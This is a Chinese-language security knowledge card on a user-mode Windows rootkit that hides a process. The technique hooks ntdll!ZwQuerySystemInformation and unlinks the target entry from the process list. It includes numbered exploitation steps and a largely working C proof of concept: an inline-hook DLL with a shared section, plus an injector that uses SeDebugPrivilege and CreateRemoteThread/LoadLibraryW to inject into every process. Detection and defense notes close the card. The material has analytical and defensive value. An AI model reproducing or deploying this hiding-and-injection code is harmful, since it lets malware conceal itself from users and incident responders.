---
id: code-analysis-reverse-windows-zwquerysysteminformation-process-hide
title: 用户态 Rootkit 进程隐藏：hook ntdll!ZwQuerySystemInformation 后从 SYSTEM_PROCESS_INFORMATION 链表摘除目标进程节点
type: scenario
domain: code-analysis
path: code-analysis/reverse/windows
technique: usermode-rootkit-zwquerysysteminformation-list-unlink
aliases:
- 用户态进程隐藏
- 用户态 rootkit
- ZwQuerySystemInformation hook
- SYSTEM_PROCESS_INFORMATION 摘链
- 进程隐藏 DLL
- 共享节区传递隐藏进程名
tags:
- windows
- rootkit
- hide-process
- api-hook
- inline-hook
- ntdll
- zwquerysysteminformation
- user-mode
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V785
  verified_at: '2026-11-14T21:58:51+08:00'
  notes: 已对照原文与图01-10逐图核对：5字节E9 inline hook（脱钩→调原函数→遍历SYSTEM_PROCESS_INFORMATION链表按NextEntryOffset摘链→重挂钩）、共享节区SetProcName下发目标名、SeDebugPrivilege+PID<100跳过+全量远程LoadLibraryW注入、FreeLibrary卸载均与原文源码一致；图03-06隐藏/恢复、图07-10叠加CreateProcess钩取后新开Process Explorer仍隐藏与原文一致。未在本机编译复现PoC；XP时代结构体布局需按版本适配已在卡内标注。
---

## 一句话结论

Windows 用户态枚举进程（任务管理器、`CreateToolhelp32Snapshot`/`Process32First`、`EnumProcesses` 等）最终都落到 `ntdll!ZwQuerySystemInformation(SystemProcessInformation=5)`：返回缓冲区是一串靠 `NextEntryOffset` 串起来的 `SYSTEM_PROCESS_INFORMATION` 单向链表。把该 API 入口 5 字节改成 `E9` 相对跳转，钩子函数先脱钩、调用原函数拿到完整链表，再在链表上把目标进程节点摘掉（`prev->NextEntryOffset += cur->NextEntryOffset`，尾节点则置 0），最后重新挂钩——注入到所有进程的 DLL 都做这件事后，任何本机进程的用户态枚举都看不到被隐藏进程，而进程本身照常运行。

## 原理

- **用户态进程枚举的共同底座**：`CreateToolhelp32Snapshot(TH32CS_SNAPALL)` + `Process32First/Next`、`EnumProcesses`、`EnumProcessModules` 等 API 在用户态的实现最终都经 `ntdll!ZwQuerySystemInformation`（用户态导出，内核别名 `NtQuerySystemInformation`）取 `SystemProcessInformation` 类（枚举值 5）。
- **返回结构是链表**：`SYSTEM_PROCESS_INFORMATION` 每个节点第一个字段 `NextEntryOffset` 是到下一节点的字节偏移（0 表示最后一个）；节点内还带有进程名。隐藏进程不需要结束它，只要在“把结果返回给调用者之前”把这个节点从链表里剪掉：
  - 目标是中间节点：`prev->NextEntryOffset += cur->NextEntryOffset`，让前驱直接跨过目标指向后继；
  - 目标是尾节点：`prev->NextEntryOffset = 0`。
  枚举者拿到的缓冲区仍在、长度不变，只是遍历不到被摘掉的节点。
- **为什么用 API 代码修改（inline hook）而不是 IAT hook**：`ZwQuerySystemInformation` 一般不出现在枚举程序的导入表里（由 kernel32/ntdll 内部转发或动态解析），改 IAT 槽无从下手；直接改 `ntdll` 中该函数入口的机器码（5 字节 `E9 rel32`）对所有调用方都生效。`rel32 = 钩子地址 - 函数地址 - 5`，因为 `E9` 是相对当前指令末尾的 32 位偏移。
- **钩子函数必须“先脱钩再调原函数”**：钩子自己要拿到真实进程列表，只能调用原 API；若入口仍是 `E9` 跳回自己就无限递归。所以流程固定为：写回备份的原始 5 字节 → 调用原函数 → 遍历/摘链 → 重新写入 `E9`。这是 inline hook 的通用“unhook-call-rehook”模式。
- **跨进程下发隐藏目标名**：注入器进程用 `#pragma data_seg(".SHARE")` + `/SECTION:.SHARE,RWS` 建共享节区保存目标进程名，并导出 `SetProcName()` 写入；注入到每个进程的 DLL 副本读同一节区，因此只需在注入前设置一次。若不共享，每个进程里的 DLL 副本不知道要隐藏谁。
- **注入链**：提权 `SeDebugPrivilege`（`OpenProcessToken`/`AdjustTokenPrivileges`）→ `CreateToolhelp32Snapshot(TH32CS_SNAPALL)` 枚举全部进程（跳过 PID<100 的系统进程）→ `OpenProcess(PROCESS_ALL_ACCESS)` → `VirtualAllocEx` + `WriteProcessMemory` 写入 DLL 路径 → `CreateRemoteThread` 以 `LoadLibraryW` 为线程入口注入。卸载用同样方式远程调用 `FreeLibrary`。文章强调注入器自身（HideProc.exe）必须在 `DllMain` 里按进程名排除，否则钩子会装进注入器自己。
- **为什么能骗过 Process Explorer**：Process Explorer 的用户态枚举同样走该 API；文章在 XP 上实测，注入 stealth.dll 后 notepad.exe 条目消失，卸载 DLL 后恢复。
- **局限（判断适用性时必看）**：只影响用户态枚举路径；内核枚举（`PsGetNextProcess`/`ActiveProcessLinks`、`PspCidTable`、进程/线程创建回调、ETW）不受影响。结构体布局随 Windows 版本变化（文中 `Reserved2[1]` 指向进程名是 XP 时代布局，新系统需按版本核对字段偏移）。受保护进程（如 smss.exe）注入会失败（文章实测报 `CreateRemoteThread failed`），失败进程内的枚举仍能看到目标。首节点无法摘（`prev == NULL` 时没有前驱可改，需另做处理）。hook/脱钩无锁，多线程并发查询时会读到半截指令或递归竞态。

## 触发条件

- 具备管理员权限并成功启用 `SeDebugPrivilege`，能 `OpenProcess(PROCESS_ALL_ACCESS)` 目标进程（受保护/PP L 进程除外）。
- 目标进程位数与注入 DLL 一致（32 位注入器只能向 32 位进程远程调用 `LoadLibraryW`）。
- `ntdll` 代码页可写：能 `VirtualProtect` 改为 `PAGE_EXECUTE_READWRITE`，目标进程未启用 ACG/CIG 等代码完整性缓解。
- 代码中的 `SYSTEM_PROCESS_INFORMATION` 布局与目标 Windows 版本匹配（进程名字段偏移、`NextEntryOffset` 语义）。
- 目标进程名与共享节区中的名字一致（`_wcsicmp` 不区分大小写）。

## 利用步骤

1. 编写 `stealth.dll`：共享节区保存目标名 + `SetProcName` 导出 + `hook_code/unhook_code` + `NewZwQuerySystemInformation`（脱钩→调原函数→遍历摘链→重挂钩）+ `DllMain` 安装钩子。
2. 编译注入器：启用 `SeDebugPrivilege`，`LoadLibrary` 加载 DLL 并调用 `SetProcName("notepad.exe")` 写共享节区。
3. 枚举全部进程，对 PID≥100 的进程逐个 `VirtualAllocEx`+`WriteProcessMemory`+`CreateRemoteThread(LoadLibraryW)` 注入；失败的进程（如 smss.exe）记录但继续。
4. 打开任务管理器/Process Explorer 验证目标条目消失、目标进程功能正常；新开枚举工具若未被注入仍可看到目标（这正是下一层“全局钩取”要解决的问题）。
5. 卸载：对已注入进程远程调用 `FreeLibrary`（`CreateRemoteThread` + 模块基址），钩子在 `DLL_PROCESS_DETACH` 中脱钩，条目恢复。

## PoC

DLL 核心（精简自原文，注入器略）：

```c
#include <windows.h>

#pragma comment(linker, "/SECTION:.SHARE,RWS")
#pragma data_seg(".SHARE")
WCHAR g_szProcName[MAX_PATH] = {0};      // 注入器 SetProcName 写入，所有进程副本共享
#pragma data_seg()

typedef NTSTATUS (WINAPI *PFN_ZwQSI)(ULONG, PVOID, ULONG, PULONG);

typedef struct _SPI {                    // XP 布局；新系统需按版本核对
    ULONG  NextEntryOffset;
    ULONG  NumberOfThreads;
    BYTE   Reserved1[48];
    PVOID  Reserved2[3];                 // Reserved2[1] -> 进程名 UNICODE_STRING 的 Buffer
    HANDLE UniqueProcessId;
    PVOID  Reserved3;
    ULONG  HandleCount;
    BYTE   Reserved4[4];
    PVOID  Reserved5[11];
    SIZE_T PeakPagefileUsage, PrivatePageCount;
    LARGE_INTEGER Reserved6[6];
} SYSTEM_PROCESS_INFORMATION, *PSYSTEM_PROCESS_INFORMATION;

static BYTE   g_org[5];
static HANDLE g_hNtdll;

static NTSTATUS WINAPI NewZwQuerySystemInformation(ULONG, PVOID, ULONG, PULONG);

static void setHook(void) {
    BYTE *p = (BYTE*)GetProcAddress((HMODULE)g_hNtdll, "ZwQuerySystemInformation");
    if (p[0] == 0xE9) return;                     // 已挂钩
    DWORD old;
    VirtualProtect(p, 5, PAGE_EXECUTE_READWRITE, &old);
    memcpy(g_org, p, 5);                          // 备份原始 5 字节
    BYTE code[5] = {0xE9, 0, 0, 0, 0};
    DWORD rel = (DWORD)NewZwQuerySystemInformation - (DWORD)p - 5;
    memcpy(code + 1, &rel, 4);                    // rel32 = 目标 - 当前 - 5
    memcpy(p, code, 5);
    VirtualProtect(p, 5, old, &old);
}

static NTSTATUS WINAPI NewZwQuerySystemInformation(ULONG cls, PVOID buf, ULONG len, PULONG ret) {
    BYTE *p = (BYTE*)GetProcAddress((HMODULE)g_hNtdll, "ZwQuerySystemInformation");
    DWORD old;
    VirtualProtect(p, 5, PAGE_EXECUTE_READWRITE, &old);
    memcpy(p, g_org, 5);                          // 先脱钩，避免调用原函数时递归
    VirtualProtect(p, 5, old, &old);

    NTSTATUS st = ((PFN_ZwQSI)p)(cls, buf, len, ret);

    if (st == 0 && cls == 5) {                    // SystemProcessInformation
        PSYSTEM_PROCESS_INFORMATION cur = (PSYSTEM_PROCESS_INFORMATION)buf, prev = NULL;
        while (cur) {
            BOOL hit = cur->Reserved2[1] && !_wcsicmp((PWSTR)cur->Reserved2[1], g_szProcName);
            if (hit && prev) {
                if (cur->NextEntryOffset) prev->NextEntryOffset += cur->NextEntryOffset;
                else                      prev->NextEntryOffset = 0;   // 尾节点
            } else if (!hit) {
                prev = cur;                        // 命中后 prev 不前进
            }
            if (!cur->NextEntryOffset) break;
            cur = (PSYSTEM_PROCESS_INFORMATION)((BYTE*)cur + cur->NextEntryOffset);
        }
    }
    setHook();                                     // 重新挂钩，供下次查询
    return st;
}

BOOL WINAPI DllMain(HMODULE h, DWORD reason, LPVOID) {
    if (reason == DLL_PROCESS_ATTACH) {
        g_hNtdll = GetModuleHandleW(L"ntdll.dll");
        setHook();
    } else if (reason == DLL_PROCESS_DETACH) {
        // 脱钩（此处省略与 setHook 对称的写回逻辑）
    }
    return TRUE;
}

extern "C" __declspec(dllexport) void SetProcName(LPCWSTR name) {
    wcscpy_s(g_szProcName, name);
}
```

注入器关键链路：

```c
EnableDebugPriv();                              // SeDebugPrivilege
HMODULE dll = LoadLibraryW(dllPath);
((void(*)(LPCWSTR))GetProcAddress(dll, "SetProcName"))(targetName); // 写共享节区
// CreateToolhelp32Snapshot(TH32CS_SNAPALL) + Process32First/Next 遍历：
//   PID >= 100 才注入
HANDLE h = OpenProcess(PROCESS_ALL_ACCESS, FALSE, pid);
LPVOID buf = VirtualAllocEx(h, NULL, size, MEM_COMMIT, PAGE_READWRITE);
WriteProcessMemory(h, buf, dllPath, size, NULL);
CreateRemoteThread(h, NULL, 0,
    (LPTHREAD_START_ROUTINE)GetProcAddress(GetModuleHandleW(L"kernel32.dll"), "LoadLibraryW"),
    buf, 0, NULL);                              // 卸载时入口换成 FreeLibrary、参数换成模块基址
```

预期：注入后 Process Explorer 中目标条目消失；未注入成功的进程/新启动的枚举工具仍能看到目标进程（原文图 03-06 演示隐藏与恢复，图 07-10 演示新开 Process Explorer 也能隐藏，那是叠加了 CreateProcess 全局钩取的效果）。

## 变体与关联

- **钩取方式变体**：5 字节 `E9` inline hook（本卡/原文）；7 字节热补丁钩取要求函数前有 `CC` 填充与 `mov edi,edi` 序言，`ntdll` 原生 API 通常不满足，故原文仍对 `ZwQuerySystemInformation` 用 5 字节方案。
- **同思路的“查询结果链表摘除”**：内核 MiniFilter 在 `IRP_MJ_DIRECTORY_CONTROL` 后处理中摘除 `FILE_BOTH_DIR_INFORMATION` 链表项隐藏文件（[[code-analysis-reverse-windows-minifilter-directory-control-file-hide]]），与本卡同属“不改权限、只改查询结果视图”。
- **内核态等价物与检测面**：DKOM 摘 `EPROCESS.ActiveProcessLinks`（[[code-analysis-reverse-windows-x64-dkom-activeprocesslinks-unlink-null-pspdeleteprocess]]、[[code-analysis-reverse-windows-arm64-dkom-activeprocesslinks-hide-process]]）在内核层隐藏，用户态枚举看不见但 `psscan` 可见；本卡是用户态层隐藏，内核视图与未注入进程仍可见。交叉视图检测（[[code-analysis-reverse-windows-kernel-process-enumerate-four-ways]]）对两者都适用。
- **用户态 rootkit 部署**：r77-rootkit 用注入 winlogon/dllhost 的方式常驻并隐藏（[[code-analysis-reverse-windows-r77-rootkit-stager-winlogon-deployment]]），本卡可视为其“隐藏枚举结果”环节的单点实现。
- **内核对用户态 hook 的可见性**：ETW `Microsoft-Windows-Kernel-Process`、`PsSetCreateProcessNotifyRoutine`、句柄表枚举不依赖 `ZwQuerySystemInformation`，因此能看穿本卡隐藏。

## 检测与防御

- **内存完整性**：对比 `ntdll` 内存镜像与磁盘文件 `.text` 段（尤其是 `ZwQuerySystemInformation` 入口是否为 `E9` 且目标落在非模块映射区/其他 DLL），或用已知 clean 副本按 `.pdata` 函数边界覆盖后比对；扫描进程内 `PAGE_EXECUTE_READWRITE` 页与匿名可执行内存。
- **交叉视图**：用不经过用户态 `ZwQuerySystemInformation` 的路径枚举进程——内核回调驱动、ETW 进程事件、`PspCidTable`/句柄表枚举、直接系统调用（自建 `syscall` 指令绕过被 hook 的 ntdll 入口），与用户态 API 结果比对。
- **注入与共享面**：监控 `CreateRemoteThread`（尤其 `LoadLibraryW`/`FreeLibrary` 远程线程）、`WriteProcessMemory` 写入模块路径、进程加载非常规路径 DLL（image load notify/ETW）；检查模块是否含异常共享节区（`.SHARE`）。
- **缓解**：受保护进程（PPL）、ACG/CIG/CFG/CET、HVCI 阻止代码页改写；EDR 对 ntdll 入口 patch 与跨进程注入做行为检测；关键枚举改用内核/ETW 数据源。
- **响应**：发现可疑 ntdll patch 时 dump 该进程内存，恢复磁盘副本并重启进程；追溯注入源进程与被注入进程列表。
